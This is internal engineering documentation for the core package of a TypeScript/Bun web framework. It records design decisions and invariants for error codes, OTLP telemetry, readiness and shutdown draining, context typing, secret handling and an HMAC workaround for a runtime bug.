**gRPC (`:4317`) is out of scope** — it needs HTTP/2 and protobuf, and both the `:4317` port and a
non-`http/json` `OTEL_EXPORTER_OTLP_PROTOCOL` throw `X_OTLP_PROTOCOL_UNSUPPORTED` naming `:4318`.
A boot that must not throw asks `tryOtlpEndpoint(signal)` first.

**Three OTLP variables, three codes, `As of 2026-08-22`** — `X_OTLP_ENDPOINT_INVALID`,
`X_OTLP_HEADERS_INVALID`, `X_OTLP_PROTOCOL_UNSUPPORTED`, one per variable an operator sets. The
headers one is not a duplicate of the endpoint one: `otlpHeaders` percent-decodes, so `%zz` in
`OTEL_EXPORTER_OTLP_HEADERS` used to take the process down with a bare `URIError` at exporter
construction, and raising the ENDPOINT code instead would send the first reader of
`x errors explain` to inspect a variable that is fine. A title is what an agent reads first, and an
accurate `cause:` does not rescue one that misdirects. The header **key** is in the cause, the fix
and `meta`; the **value** is in none of them — it is the collector's credential.

`error-reporter.ts` is the same shape a third time: `ErrorReporter`, a no-op default, a memory
reporter for tests, and a transport on the wire (`error-reporter-sentry.ts`, an optional separate
export — the DSN is the app's typed env, never a constant here). `reportError` never throws and
never awaits. **Four packages call it, seven call sites, `As of 2026-08`** — and unlike the
recorders it is not one per package, because `realtime` has two files that can see a throw:

| Package | Call site |
|---|---|
| `@ultimat3/http` | `stages.ts` — `status >= 500` only |
| `@ultimat3/jobs` | `execute.ts`, inside `executeJob`: the one frame still holding the thrown value, where the loop above it sees a message string |
| `@ultimat3/realtime` | `sync-node.ts` (three) and `sync-upgrade.ts` (one) |
| `@ultimat3/flags` | `runtime.ts` — `source: 'process'`, severity `warning` |

`configureErrorReporting({ release })` is fed the build id `serve.ts` already computed — never a
second deploy identity. Trace and span resolve as a **pair**, from one source and never field by
field: a caller-supplied `traceId` picking up the ambient `spanId` produced reports naming a span
in a different trace, which is worse than no span because it looks authoritative.

`METRICS_PATH` is served by `@ultimat3/cli`'s `metrics-endpoint.ts`, on `METRICS_PORT` (9090) and
**not** on the role's HTTP port: the chart's ingress routes `/` to `web`, so `/metrics` beside
`/healthz` would be the app's route patterns and error rates on the internet. Every role opens it,
including the three that open no other socket — `queue_depth` belongs to one of them.

**The root is not a preference.** `bunfig.toml`'s `preload = ["./scripts/test-setup.ts"]` is what
installs `@ultimat3/testing`'s matchers, and Bun reads `bunfig.toml` from the cwd — so `bun test`
run inside `packages/core` loads no preload and 17 tests in `secrets.test.ts` die on
`expect(...).rejects.toBeUltimateError is not a function`, which reads as this package's failure
and is the shell's. `.github/workflows/ci.yml`'s `package` job spawns `bun test ./packages/<pkg>`
with `cwd` at the root for the same reason (`scripts/coverage-gate.ts`).

`markReady()` means **bound**, and readiness means **usable** — two different facts since
`registerReadinessCheck(name, check)`. `/readyz` is ready only when the state is `ready` AND every
named check passes, and `HealthReport.checks` carries them by name because "alert on check
failures by check name" is not writable against a boolean. `HealthReport.registered` carries the
COUNT beside it, `As of 2026-08-22`: `checks: {}` reads identically for "every check passed" and
"nobody registered one", and only the second is a `/readyz` meaning no more than "the socket is
bound". Reported, never enforced — **an empty registry is still `ready`, and `/readyz` still
answers 200**: `Object.values({}).every(…)` is vacuously true, and that is deliberate so a role
with no dependency does not have to invent a check to boot. `registered` is the field a caller
reads to tell "all checks passed" from "there were none".

`readinessChecks()` builds its record through `Object.fromEntries`, never by assigning
`results[name]` — assignment to the one name `__proto__` sets the PROTOTYPE rather than adding a
key, so a check by that name disappeared from the report and a `failing` one answered 200. Checks are **synchronous** on purpose:
a probe that awaits a network call turns a slow dependency into a wedged endpoint and a restart
loop, so the owner of the dependency keeps a boolean fresh and this reads it. Liveness ignores
them — a database outage that failed `/healthz` would restart the whole fleet into the same
outage. The registration returns its unregister, same shape and same ownership rule as
`onShutdown`; `readinessCheckCount()` is the leak probe.

**`drain()`'s memo is published BEFORE the first hook runs, `As of 2026-08-22`, and that ordering
is the whole of the function.** A hook may call back into `drain()` and one does — `handle.stop()`
in `@ultimat3/http` is `drain('manual')`, and an `accept` hook is exactly where a server stops
listening — while `settleWithin` invokes a hook SYNCHRONOUSLY. `drainPromise = (async () => …)()`
had therefore not assigned when the first hook ran: the re-entrant call read `undefined`, started a
second whole drain and recursed **~4,700 deep** until the stack ran out, every level swallowed by
`settleWithin` as `shutdown hook failed`. The guard and the registration are now one synchronous
step (`jobs`' `worker.ts` states the same rule), with the phases in `runDrain`.

**The drain deadline is enforced, not merely computed, and there is no unbounded state.**
`ShutdownReason.deadlineAt` was always handed to every hook and **no hook has ever read it** —
`jobs`' worker awaits every in-flight job and `driver.close()`, `jobs`' scheduler awaits its round,
`realtime`'s `listenSyncNode` awaits `node.drain()`'s own grace, `http`'s `server.ts` awaits
`server.stop()` — so before 2026-08 `configureLifecycle({ deadlineMs: 100 })` bounded nothing:
measured, one 5-second `accept` hook drained in **5053ms**, state pinned at `draining`. `runPhase`
now races each hook against the time left before `deadlineAt` (`lifecycle-deadline.ts`'s
`settleWithin`, split out so the race cannot reach this file's state) and an overrun is
**ABANDONED** — the drain resolves, the later phases still run, and `installSignalHandlers` reaches
`process.exit(0)`. Merely logging would leave the kubelet to SIGKILL at the grace period, which is
the every-deploy job duplicate draining exists to prevent; the abandoned hook keeps running with
nobody reading it, and that cost is named in the log line rather than hidden. `settleWithin`
attaches a rejection handler unconditionally: an abandoned hook that rejects later has nobody left
awaiting it, and the unhandled rejection would kill the process the drain is ending cleanly.

Three rules follow and none is optional. **The budget is the WHOLE drain's**, read per hook off
`deadlineAt`, so a hook that spends it leaves none for the ones behind — the sum of the phases is
bounded, not each phase separately, which is what `terminationGracePeriodSeconds` means. A budget
already spent still lets a *synchronous* hook finish (a resolved promise settles on a microtask,
the 0ms timer on a macrotask), so closing a pool costs nothing it does not already have.
**The in-flight wait leaves the later hooks a slice, `As of 2026-11-19`.** With a stuck request and
any `inflight`/`close` hook registered, `waitForIdle` gets the remaining budget less
`laterHooksReserveMs()` = min(2 s, `deadlineMs` / 5): a request that overran used to spend the whole
budget, and the OTLP flush and the pool close then started with 0 ms left. The total still ends
within `deadlineMs`, the timeout cause names the reserve, and with no such hook the wait keeps the
whole budget as before (`lifecycle-deadline.test.ts`).
**`DEFAULT_DEADLINE_MS` (25s) applies whether or not an app sets one** — an opt-in deadline would
have left `worker`, `scheduler` and `sync` unbounded, i.e. a mechanism claiming more than it
enforces; abandoned at 25s a worker exits clean, its row's visibility lease lapses and another
worker re-claims it, which is what at-least-once already promises, and the alternative is the same
duplicate delivered by SIGKILL with no line naming what overran. The lever is a **larger** value —
`configureLifecycle({ deadlineMs: 600_000 })` for a 10-minute job — and the `X_SHUTDOWN_TIMEOUT`
`fix:` says so, because whoever reads it at 3am learns the knob from the line. **The budget is real
monotonic time (`systemClock`), never the injected `clock`**: `waitForIdle` sleeps on a real
`setTimeout`, so a frozen clock advanced an hour handed the drain a 16-minute grace period the
kubelet would never honour. `clock` still owns `uptimeMs`. `drainDeadlineMs()` is the one place the
budget is decided and the only thing a test can pin — 25s is above any drain a test can wait out.

**A readiness grace runs before the `accept` phase, `As of 2026-09-23`** (`lifecycle-grace.ts`).
Closing the listener the instant `/readyz` flipped left Kubernetes endpoints pointing at a closed
socket, and a POST in that window got a 502. `readinessGraceMs` — `drain.readinessGraceMs` in
`app.config.ts`, handed over by `@ultimat3/http`'s `ServerOptions.drain` — is waited out with
`/readyz` at 503 and the socket open, and it is **added** to `deadlineMs`, never taken from it: the
deadline starts after the grace, so a chart's `terminationGracePeriodSeconds` must exceed
`readinessGraceMs + deadlineMs` (5 s + 25 s by default). Unset, it is 0 in development/test and
5000 everywhere else, **including a process naming no environment** — fail closed, the same
`fallback: 'production'` `assertNoDevSecretsOutsideLocal()` (`dev-secrets.ts`) reads.

`impersonate(actor, reason, fn)` is the ONE door through `withChildContext({ actor })`. It stamps
the caller onto the child as `Actor.onBehalfOf`, so `actorLabel` renders
`service:eng-7→user:cust-99@org-3` and a refund issued during a support session can never read as
the customer's. The non-blank-reason assert is `@ultimat3/entity`'s `crossTenant()` template
verbatim — two escapes from the framework's default posture should not look like two things. Do
not add a second impersonation path.

**`ERROR_DOCS_URL` replaced `ERROR_DOCS_BASE` + `errorDocsUrl(code)` `As of 2026-08-23`, and it is
a breaking change** — it lands in the next major, not in the released line. `https://ultimate.dev/errors/<code>` answered **404**, host included, on every error the
framework has ever thrown — including the first line a new agent reads (`x --json` →
`"docs":"https://ultimate.dev/errors/X_CLI_UNKNOWN_COMMAND"`). A dead link in every error is a
defect under axiom 4, and it is not "not built yet": `wiki/` is the only public documentation
surface there is. There is no per-code URL because there is no per-code ANCHOR — codes live in
`wiki/Error-Codes.md` as TABLE ROWS, and a `#X_DB_DRIFT` fragment would be a second dead
declaration rather than a fix for the first. So the function is gone rather than kept with an
ignored parameter, and `descriptor()` lost its `code` parameter with it. A package constructing an
`UltimateError` now OMITS `docs:` entirely and lets the constructor resolve the registered
descriptor — one URL, one place, instead of the fifteen packages that each spelled the base out.

Every `UltimateError` carries `retry` (`terminal | retryable | retry-after`), **defaulting to
`terminal`** — fail closed, because a client retrying on `status >= 500` hammers `X_DB_DRIFT` and
`X_TENANCY_UNSCOPED`, which are permanent config faults. `registerErrorRetry()` is the one
registration path and it refuses to reclassify a core code, the same way `registerErrorStatus`
refuses to remap one. A new code in any package should be classified beside its declaration.

Two readers of that table, and picking the wrong one is a live defect. `retryFor(code)` answers
*what to do* and fails closed; `declaredErrorRetry(code)` answers *what somebody declared* and is
`undefined` when nobody did. `retry` on the instance is `init.retry ?? retryFor(code)`, so every
unclassified error already reads `terminal` — a caller deciding whether to STOP work in flight
(`@ultimat3/jobs`' executor) must read `declaredErrorRetry`, or it dead-letters attempt 1 of every
job in every app whose codes nobody classified. An instance `retry: 'terminal'` on an **unregistered**
code is indistinguishable from the default and is therefore read as unclassified; registering the
code is the one way to have it honoured.

- `Ctx` carries a string index signature so apps can augment `CtxServices` for `ctx.posts`. The
  cost is a real axiom-3 hole: `ctx.anything` type-checks as `unknown`, so a service nobody
  declared and nobody installed reads as a value rather than a build error (`examples/dummy`
  shipped `ctx.storage.ensureBucket()` against a method no package has). Deleting the signature
  is the fix and a breaking change; until then `ctx.services['mail']` is the honest late-bound
  path and a declared augmentation is the only typed one. **Measured 2026-08:** deleting the
  signature compiles core clean on its own, and the augmentation seam survives untouched — an
  augmentation adds NAMED members and `Ctx extends CtxServices` picks them up with no index
  signature at all. What is unmeasured is the rest of the tree: the change is only a build error
  where an app reads an undeclared service, which is the point, but `examples/dummy` ships one
  such read and it would land on the app gate's ratchet. Land it as its own change, alone, with a
  full `bun run verify` — never folded into another branch.

- **`Ctx extends CtxFacts, CtxServices`, and `createContext` holds the framework's ONE irreducible
  assertion** (`As of 2026-08-24`). Different hole from the bullet above, and the note there —
  "an augmentation adds NAMED members and `Ctx extends CtxServices` picks them up with no index
  signature at all" — is exactly why: those NAMED members are then REQUIRED of every value typed
  `Ctx`, and no framework function can obtain them. They arrive through `init.services` (a
  `ServiceBag`, string-indexed) and through `installedServices()`, which returns the same. So
  `createContext` cannot type-check its own literal against `Ctx`, and neither could
  `@ultimat3/http`'s `createRequestContext`, which failed to compile inside `examples/dummy` with
  `TS2739: missing posts, orgs` while this repo's own gate — augmenting nothing — stayed green.

  `CtxFacts` is everything the FRAMEWORK sets; `Ctx` is that plus `CtxServices`. Structurally
  identical for a reader, and everything for a constructor. It bought two deletions: the `preview`
  assertion is gone (that value is honestly a `CtxFacts`, which is also what a `ServiceFactory`
  receives — a factory has never been able to read a sibling service and the type now says so),
  and `@ultimat3/http` has **no assertion at all**, because `createRequestContext` composes
  `createContext()` instead of building a second context beside it.

  **One `as Ctx` remains and four alternatives were built and measured before it was kept.**
  `Partial<CtxServices>` removes it and makes `ctx.posts` `PostRepo | undefined` for every app —
  true, and a breaking change to the documented seam. Typing `CtxInit.services` as `CtxServices`
  moves the proof to the caller and breaks every internal `createContext()` in an app's program,
  because an app typechecks this tree's sources through its project references. A generic
  `createContext<S>` returns a context no framework caller can pass where a `Ctx` is wanted. An
  overload whose implementation signature returns the looser type compiles only through
  TypeScript's documented bivariance hole — the same assertion, laundered. The file header carries
  this list; the structural repair is a major and belongs with the index-signature deletion above.

- Tests that touch the registry, the lifecycle or the listener table must call
  `resetErrorCodes()` / `resetLifecycle()` / `resetListeners()`.

- `onShutdown`'s return value is the unregister, and every caller that can be started twice owns
  it — `@ultimat3/http`'s `server.ts`, `@ultimat3/realtime`'s `listenSyncNode`, `@ultimat3/jobs`'
  worker, `@ultimat3/cli`'s `hold.ts`. `shutdownHookCount()` is the test-only probe, the same
  shape as `idleWaiterCount()`: a count that climbs across a start/stop cycle is a leak.

- The error-code registry is process-global and every package fills it once, at import time. A
  test that resets it must take `errorCodeSnapshot()` first and call the returned undo in
  `afterAll` — a reset that is not handed back strips the titles of every package imported before
  that file, and their errors render the humanised fallback (`X_DB_DRIFT: db drift`) for the rest
  of the run. That is a load-order flake: green locally, red on whichever CI ordering hits it.

- Tests that call `configureCursorSigning()` must restore the previous secret, or call
  `resetCursorSigning()` — the only way back to "unconfigured", which restoring a literal cannot
  express. The secret itself is read inside `sign()`, never at module scope: `openSecrets()` runs
  during boot, so a module-scope read signed a whole process's cursors with the dev key while
  `ULTIMATE_CURSOR_SECRET` was set and `x doctor` merely warned. Same call-time rule as
  `@ultimat3/auth`'s `oauth-cookie.ts` / `oauth-exchange.ts`; new secrets follow it.

- `PRIMITIVE_KINDS` is the executable copy of the eight-primitive rule — `PrimitiveKind` derives
  from it, so the list and the type cannot drift. A ninth entry fails `registrar.test.ts`, which
  is the point: a new capability arrives as a factory over an existing primitive (`llm()` returns
  an `action`), never as a new kind.

## Moved 2026-10-07 — out of the agent notes, for the size ceiling

- **`core → schema` replaced five copies**: `describeValue`, `charCount`, `CURRENCY_CODE_PATTERN`,
  `SCHEMA_ERROR_CODES` and `isIanaZoneName` each lived in both packages until the edge was declared.
- **`Ctx`'s one `as Ctx`**: four alternatives were measured and refused; they are listed in the
  header of the file holding `ctxOf`. The structural repair is a major, landed alongside the
  deletion of `Ctx`'s string index signature.
- **The whole `./page` subpath measured 16,975 B** (`As of 2026-10-05`, `page-bundle.test.ts`);
  `rpc`'s figure is in `packages/action/CLAUDE.md`, `queryClient`'s in `packages/query/CLAUDE.md`.

## 2026-11-02 — a finished scope refuses writes (plan 101, slice 02)

`abandonment()` answers the ambient signal's reason when it was aborted with a branded one, the same object; a client hang-up is Bun's uncoded `AbortError`, so `undefined`. `runToCompletion(fn)` gives a fresh signal and no deadline through `withChildContext`'s own build (`derivedContext`), so managed services rebuild over it.

Moved out of `CLAUDE.md` at its ceiling: `timing-safe-equal.ts` is the one constant-time comparison (`auth`, `storage`). `format-bytes.ts` is one `formatBytes(bytes)`, 1024-base, `b|kb|mb|gb`, for byte counts in error messages; not `@ultimat3/ui`'s locale-formatted decimal one. Unmechanised: review catches a third.

## Moved out 2026-11-02 (plan 101 wave 1, the `CLAUDE.md` ceiling)

Verbatim from [`packages/core/CLAUDE.md`](../../packages/core/CLAUDE.md), which keeps the rule in one line.

### Invariants

- **`seal.ts` adds no variable for the CURRENT key** — `findMasterKey()`, the same call
  `installSecrets()` makes. Retired keys are `ULTIMATE_SECRETS_RETIRED_KEYS`, written into
  `secrets.enc.json` by `x secrets rotate`; the ring memo is keyed by its source strings, never by
  time. Constants, `parseMasterKey`, `masterKeyId`, `importKey` and the base64 codec are
  `secrets.ts`'s — no second set. `seal-errors.ts` runs nothing at import: its titles are in
  `CORE_CODE_TITLES` and its retry class in `CORE_ERROR_RETRY`, so it is no `sideEffects` anchor.
  The wire form `x1.<keyId>.<iv>.<ciphertext+tag>` and the AAD string are persisted data: a change
  is `x2`, never an edit.

### Lifecycle and readiness

- **The drain deadline is enforced**: `runPhase` races each hook against the time left before
  `deadlineAt` (`lifecycle-deadline.ts`'s `settleWithin`) and ABANDONS an overrun, logging it
  (`X_SHUTDOWN_TIMEOUT`, whose `fix:` names `configureLifecycle({ deadlineMs })`). The budget is the
  WHOLE drain's; `DEFAULT_DEADLINE_MS` (25 s) always applies; it is real monotonic time
  (`systemClock`), never the injected `clock`. `drainDeadlineMs()` is the one decision point.
  `settleWithin` attaches a rejection handler unconditionally.

## Moved out 2026-11-03 (plan 101 wave 2, the `CLAUDE.md` ceiling)

Verbatim from [`packages/core/CLAUDE.md`](../../packages/core/CLAUDE.md), which keeps each rule's first sentence and points here.

### Lifecycle and readiness

- Every `UltimateError` carries `retry` (`terminal | retryable | retry-after`), **defaulting to
  `terminal`**. `registerErrorRetry()` is the one registration path and refuses to reclassify a
  core code. Two readers: `retryFor(code)` (what to do, fails closed) and
  `declaredErrorRetry(code)` (what was declared, `undefined` otherwise) — a caller deciding whether
  to STOP work in flight (`@ultimat3/jobs`' executor) reads the second. An instance `retry` on an
  unregistered code reads as unclassified.

- `markReady()` means **bound**; readiness means **usable** — `registerReadinessCheck(name, check)`.
  `/readyz` is ready when the state is `ready` AND every check passes. `HealthReport.registered` is
  the count (an empty registry is still `ready`, deliberately). `readinessChecks()` builds through
  `Object.fromEntries` (a check named `__proto__`). Checks are **synchronous**; liveness ignores
  them. The registration returns its unregister; `readinessCheckCount()` is the leak probe.


### Metrics, tracing, reporting

- `error-reporter.ts`: `ErrorReporter`, no-op default, memory reporter for tests, Sentry transport
  (`error-reporter-sentry.ts`, optional export). `reportError` never throws, never awaits. Callers:
  `@ultimat3/http` `stages.ts` (`status >= 500`), `@ultimat3/jobs` `execute.ts`, `@ultimat3/realtime`
  `sync-node.ts` and `sync-upgrade.ts`, `@ultimat3/flags` `runtime.ts`. `configureErrorReporting({
  release })` takes the build id `serve.ts` computed. Trace and span resolve as a PAIR.

## Moved out 2026-11-03 (plan 101 wave 3, the `CLAUDE.md` ceiling)

Gotchas:
- `exactOptionalPropertyTypes` is on — declare optional fields as `x?: T | undefined`.
- `noPropertyAccessFromIndexSignature` is on — `ctx.services['mail']`, not `.mail`.
- `Ctx` carries a string index signature so apps can augment `CtxServices`; the cost is that
  `ctx.anything` type-checks as `unknown`. Deleting it is a breaking change, measured to compile
  core clean; land it alone, with a full `bun run verify`.
- **`Ctx extends CtxFacts, CtxServices`, and `ctxOf` holds the framework's ONE irreducible
  `as Ctx`.** `CtxFacts` is what the framework sets (and what a `ServiceFactory` receives); an
  augmentation's named members are required of every `Ctx`, and no framework function can obtain
  them. `@ultimat3/http`'s `requestContext` composes `ctxOf()` and has no assertion.
  Refused alternatives: the file header. The repair is a major, with the index-signature deletion.
- Tests that touch the registry, the lifecycle or the listener table call `resetErrorCodes()` /
  `resetLifecycle()` / `resetListeners()` — and a registry reset takes `errorCodeSnapshot()` first
  and restores it in `afterAll`, or every earlier package's titles render humanised for the run.
- `onShutdown`'s return value is the unregister, owned by every caller that can start twice
  (`@ultimat3/http`'s `server.ts`, `@ultimat3/realtime`'s `listenSyncNode`, `@ultimat3/jobs`' worker,
  `@ultimat3/cli`'s `hold.ts`). `shutdownHookCount()` is the leak probe.
- Tests calling `configureCursorSigning()` restore the previous secret or call
  `resetCursorSigning()`. The secret is read inside `sign()`, never at module scope; new secrets
  follow the same call-time rule.

- **`flightGate` HANDS its slot to a waiter** rather than releasing it. `X_FLIGHT_GATE_OVERLOADED`
  is core's own code (tier 0 cannot borrow http's `X_OVERLOADED`); `overflow:` lets a caller throw its own.

- **`client-flight.ts` INVERTS `retryDecision`'s unclassified default** through its `transient:`
  predicate: a bare `TypeError` (dead network) and an `AbortError` (the caller's cancellation) are
  indistinguishable by class. Never "simplify" it back.

- **`backoffDelay` REFUSES a non-finite bound**: `attempt`, `base`, `max` and `factor` go through
  `finiteOption` before the clamps. The trailing `return 0` is reachable only by `factor` overflow.
  It clamps to `max` **before** jitter.
- **`ClientFlight` stays `import type`-only in `action`'s and `query`'s `client.ts`** — a value import
  pulls the whole flight layer into every caller's chunk.

## Moved out for plan 101's wave 5a (`As of 2026-11-05`)

- `route-rank.ts`: Read by `@ultimat3/render`'s `compilePattern` and `@ultimat3/pwa`'s rule order — both tier 4, so the one copy lives here. `@ultimat3/http`'s trie encodes the same order by its walk, not by this number. Never a sum: 100/10/1 ranked `/:a/b/c` above `/a/:x/:y`

- **`postOtlp` (`otlp-post.ts`) retries `OTLP_RETRY_STATUSES` (429, 502, 503, 504) and a transport
  failure only**, never `isRetryableStatus`: a validating collector's 400 or 500 repeats forever. It
  calls `retryLoop`, not `retry()`, so a batch flushed inside a request outlives that request's
  signal. `timeoutMs` is the whole export; the retryable marker is a private `X_DRAINING` instance
  that never leaves the function. One log line per batch, never per attempt.

- **A readiness grace runs before the `accept` phase** (`lifecycle-grace.ts`): `/readyz` answers 503
  with the socket still open for `drain.readinessGraceMs`, ADDED to `deadlineMs` (a chart's
  `terminationGracePeriodSeconds` must exceed the sum — 5 s + 25 s by default). Unset: 0 in
  development/test, 5000 everywhere else including a process naming no environment (fail closed).

## Moved out for plan 101's wave 9 (`As of 2026-11-06`)

Verbatim from [`packages/core/CLAUDE.md`](../../packages/core/CLAUDE.md), which keeps each rule in one line and points here.

### the browser's one HTTP function (the `client-transport.ts` row's note)

`pageClient()` is the ONE `globalThis` write (`Symbol.for('ultimate.client')`); the scope's listeners live ON the handle. `clientTransport` never value-imports `clientFlight` or `traceHeaders()`: trace/budget headers reach it through the page handle's OUTBOUND SLOT (`outbound-headers.ts`). `isSuperseded` answers both `X_SUPERSEDED` and `X_CLIENT_SCOPE_CHANGED`. The fence never `bump()`s a caller's flight. A write never dedupes; a read dedupes only with a caller's `flight`. `pageClient()` reads `<meta name="ultimate-scope">` (`CLIENT_SCOPE_META`) once: content = principal, empty = anonymous (`null`), absent = UNSCOPED (`undefined`, nothing persisted). `actionPath(name)` with no `style` reads the document's `<meta name="ultimate-path-style">` (`renderedActionPathStyle()`; `CLIENT_PATH_STYLE_META` in `page-meta.ts`) and falls back to `'resource'`. A refusal's `Retry-After` and body `title` are read HERE (`client-retry-after.ts`, `remoteTitleOf`). Bytes: `page-bundle.test.ts`; `rpc`'s and `queryClient`'s in `action`'s and `query`'s CLAUDE.md `REPLAYED_HEADER` sits beside `IDEMPOTENCY_HEADER` in `client-dispatch.ts`; `withRequestId` and `withStatedDelay` are the one rule per wire key for both decoders

### Exports (the subpaths)

FIVE public subpaths. `./page` (`page.ts`): the page handle, the principal fence and the page's shared names, because any barrel import retains the error registry (~7.6 kB); `page-bundle.test.ts` pins the retained set and a 1.5 kB ceiling, and nothing that constructs an error may join it. `./outbound` (`outbound-subpath.ts`): server-only, reads `Bun.dns`. `./redis` (`redis-client.ts`): server-only, the one Redis client (`Bun.RedisClient`, `redis-subpath.test.ts`). `./render-node` (`render-node.ts`): the node brands, a leaf with no import, read by `render`. `./render-nodes` (`render-nodes.ts`): the test walker, imported by no non-test source (`render-nodes-subpath.test.ts`). One INTERNAL subpath, `./internal/error-status` (`error-status-declared.ts`, the app half of the status table): imported by `define-error.ts` and `@ultimat3/http` only, refused on the barrel by `error-status-declared.test.ts`. `src/exports/` groups three subjects; every name is still written out in `index.ts`

### one-home helpers (the row's note)

never copied (`X_HELPER_COPY`). `deprecation` holds `successorLink` and `successorPathOf`, so `rel="successor-version"` is spelt in one file; `aws-sigv4`'s `presignAwsUrl` shares `signAwsRequest`'s derivation (`signatureOver`), held equal to `Bun.S3Client`'s presign by `aws-sigv4-presign.test.ts`

### `secrets-errors.ts`'s command lines

- **`secrets-errors.ts`'s command lines are screened**: paths through `renderFixShellArg`; a
  variable name must match `/^[A-Z_][A-Z0-9_]*$/` or the line degrades to prose;
  `X_SECRETS_KEY_MISMATCH`'s command carries no key id (it is read from a file). Its seven codes
  register through `registerErrorCodes()`, so `resetErrorCodes()` drops them — take
  `errorCodeSnapshot()` first. The envelope's `kid` lets *wrong key* and *edited file* be two codes.

### `intl-cache.ts` (the row's note)

The cause quotes at most `MAX_LOCALE_EXCERPT` (35) code points; the whole tag rides in `meta.locale`

## `hmac.ts`, the one keyed hash (`As of 2026-11-06`)

- **The bug.** Bun 1.4.4: after a WebCrypto EC import fails anywhere in the process —
  `crypto.subtle.importKey('jwk', …)` with a point off the curve, which is what `@ultimat3/pwa`'s
  `importVapidKeys({ privateKey: 'AAAA' })` and a bad JWKS key do — the NEXT keyed
  `new Bun.CryptoHasher(alg, key).update()` throws that stale OpenSSL error
  (`POINT_IS_NOT_ON_CURVE`), once. Unkeyed hashing, `crypto.subtle` HMAC and `node:crypto`'s
  `createHmac` are unaffected. Found because `packages/jobs/src/webhook.test.ts` failed only when
  `packages/pwa/src/vapid.test.ts` ran first in the same process; in production one bad key made
  the next webhook signature, OAuth cookie, TOTP code, cursor or keyed fingerprint throw.
- **The fix.** `hmac(algorithm, key, data, encoding?)` in `hmac.ts`, on `createHmac`; the nine
  shipped sites (`webhook-signature.ts`, `cursor.ts`, `keyed-fingerprint.ts` ×2, auth's
  `oauth-cookie.ts`, `mfa.ts`, `client-scope.ts`, http's `webhook-hmac.ts`, ai's
  `agent-continue.ts`) and every test oracle moved onto it, byte for byte (each site's public
  function answered the same bytes for a fixed input before and after). A `data` LIST is the MAC over
  the parts' concatenation, so `webhookMac`'s canonical prefix and raw body are never joined through
  a decoder.
- **Not a hand-rolled RFC 2104 over unkeyed `Bun.CryptoHasher`** (also unaffected, and it would
  carry no polyfill): a second HMAC implementation is one more thing to keep correct, and
  `createHmac` is the runtime's own. Revisit if a browser graph ever needs `hmac()`.
- **The browser cost is real and currently unpaid.** Bun's `--target browser` polyfills
  `node:crypto` (~530 KB minified). Tree-shaking drops it from every graph that does not CALL a
  module importing `hmac.ts` — measured: an entry taking `timingSafeEqual`/`fingerprint` from the
  core barrel is 10,510 B with or without it, one taking `encodeCursor` went 9,613 → 540,306 B.
  None of the nine is browser code; a route or island budget is what would catch one that became so.
- **The guard.** `bun run keyed-hasher` (`X_KEYED_HASHER`), on the `boundaries` host check and its
  own `scripts/keyed-hasher.test.ts`: a `CryptoHasher(` with two or more top-level arguments
  anywhere outside `hmac.ts` — tests and both tracked apps included, because a test oracle hit the
  same bug. `KEYED_HASHER_EXEMPT` holds one row, the bug pin in `hmac.test.ts`, which asserts the
  raw hasher STILL throws; when Bun fixes it that test goes red — delete the test, the row
  (`X_KEYED_HASHER_EXEMPT_STALE` otherwise) and the `why:`. The helper stays.

## Moved out 2026-11-09 (plan 101 v31, the CLAUDE.md ceiling)

- **`finiteOption` / `finiteCount` (`finite-option.ts`) are the framework's ONE screen for a numeric
  option.** `finiteCount(subject, option, value, min)` takes `min: 0 | 1` because only the caller
  knows what zero means. `bun run finite-bounds` recognises a repair by the call's shape, so a
  package screen carries `Finite` in its name.


## Moved out 2026-11-28: failure capture, in full

**Failure capture is OFF by default** (`config-failure-capture.ts`, `failureCapture.enabled`;
  `x dev` forces it on): with no `FailureStore` installed nothing allocates. The OUTER
  `invoke`/`runQuery` opens one buffer (`withFailureCapture`, `failure-capture.ts`); seams record
  into it (`recordFailureFact`: entity reads, flag answers), masked and path-listed by
  `captureValue` (`failure-capture-mask.ts`). A 5xx HOLDS the buffer on the thrown value, a 4xx
  never; `reportError` releases it keyed by `errorFingerprint` over the same report
  (`failure-capture-flush.ts`). Caps: `perHour` 5 per fingerprint per process, `maxRows` 50,
  `maxBytes` 64 KiB — past one, stored `truncated`. A refused save is a log line, never awaited.
